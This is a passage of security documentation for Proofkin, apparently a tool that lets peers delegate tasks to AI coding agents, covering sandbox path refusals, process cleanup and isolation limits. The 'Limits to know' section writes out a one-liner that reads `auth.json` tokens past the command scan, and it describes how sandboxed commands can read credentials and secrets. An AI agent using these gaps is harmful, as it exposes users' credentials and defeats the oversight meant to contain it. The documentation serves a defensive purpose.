- a folder of Rust or Node.js outside the workspace, which a Copilot command may read;
- on Windows, any path on another drive of the machine, as that drive may be a share;
- a `..` that leads out of the temp folder, as Claude's sandbox may set its own. After
  `cd $TMPDIR` the bridge can't follow the command either;
- on Windows, where Claude's shell is Git Bash, that shell's own folders (`/`, `/etc`, `/tmp`,
  ...). `/c/...` is drive C.

On Windows the tables' rows for a POSIX shell are checked in the bridge as Git Bash's commands too.

A refusal says what to do instead: name files in the workspace, use `.proofkin-tmp` as the
temp folder, and remember the network is off.

A Copilot task's own session folder (`copilot/session-state/<session>` in the profile) is
refused like the rest of the profile, to the shell and to the file tools. If that folder, or a
path in it, is all a request is refused for, the reason is just ``your session folder isn't
reachable here: keep files in `.proofkin-tmp` `` (issue #5151). The reason for any other place
stays as it is: another session's folder, the rest of the profile, or a request that names
such a place too, has a `..` in a text that names the folder, may make another path of it
(`"$d-2/plan.md"`, `Split-Path $d`), may follow a link out of the folder (for a command, any such
link in the folder counts), or names the folder through a variable of its environment or `~`.

### Leftover processes after a task

When a served task finishes, fails, is cancelled, runs out of time, or the agent stops,
the agent ends leftover processes that started during the task and are still working in
its own worktree. It also ends their process trees before removing the worktree. It leaves
the agent, its ancestors, and shared provider processes alone.

In a folder used without a worktree (including read-only tasks), cleanup waits for the
last task in that folder, or in a folder inside it or containing it, to end. The cleanup
covers all those folders. A working directory there is not enough: a process must have
started during a task in the group and still descend through live parents from this
agent's provider bridge or Copilot runtime. Processes working inside an active worktree
are left for that worktree's own cleanup. Unrelated processes are left alone, including
orphans whose parent has exited. The task's audit entry records how many eligible
leftovers it found and their program names. Checks still stop their own process trees.

Limits to know:

- **Sandboxed commands can still read other files your account can read** outside the
  workspace (only the credential folders and files above are denied). They have no network
  to send them anywhere, and only the task result goes back to the peer. On older Windows
  builds or Copilot CLIs without `denied_paths`, the credential folders and files are
  readable too. For untrusted peers keep them at `workspace-write`, or run the serving
  agent under a separate OS account or in a VM/container.
- **Searches see the whole workspace.** A `grep` over the workspace folder is approved as one
  request, so it can return lines from a `.env` inside it. Keep secrets out of the workspace
  you serve (or out of Git-ignored files in it).
- **Without worktrees, the `.proofkin/` rule binds only the file tools and patches.** At
  `full`, a shell command may write any file in the workspace, as its sandbox allows: the
  scan of its text ([when a command is refused](#when-a-shell-command-is-refused)) refuses
  credential files and places outside the workspace that it plainly names, but can't tell
  what it writes, and Codex writes under its own sandbox. In a
  `--worktrees` folder, what they wrote is checked before the task's work is committed
  ([What tasks may do](#what-tasks-may-do)); in a folder without worktrees, it stays in the
  folder with no commit to check. However a change got there, the boss leaves you the merge
  of a pull request that changes `.proofkin/`: check what it changed there before you merge it.
- **No scan of a command's words keeps it from Proofkin's profiles.** The scan reads the words
  a command names, not what the shell makes of them: after a `cd` to the home folder,
  `gci -r -fi auth.json | gc` names nothing it could refuse. So a profile's tokens are safe
  from a `full` task's shell commands only where the OS sandbox denies `~/.proofkin`: on
  Windows, a Copilot CLI or Windows build without `denied_paths` ([the shell
  sandbox](#the-shell-sandbox-full)) leaves them readable. Keep the Copilot CLI current
  (`copilot update`), on a current Windows build, so that its sandbox can deny the profile.
- **Codex** confines writes and network with its own sandbox, but its sandbox does not stop
  reads outside the workspace (and on Windows the sandbox is limited). Serve Codex only to
  peers you trust, or run that agent under a separate OS account or in a container.
- Denied requests are printed in the agent's terminal (`copilot: denied ...`,
  `claude: denied ...`). Set `PROOFKIN_DEBUG_PERMISSIONS=1` to print every Copilot
  permission request.

- Each agent uses only its own profile's accounts and provider instances (see
  [Isolation guarantees](accounts-and-profiles.md)). Delegating peers never get credentials.
- Prompts from a peer you allow to delegate run with your accounts and in your workspace,
  and the result goes back to that peer: anything the task can read, the peer can see. Only
  grant `--delegate` to people you trust, and `workspace-write`/`full` to fewer still.
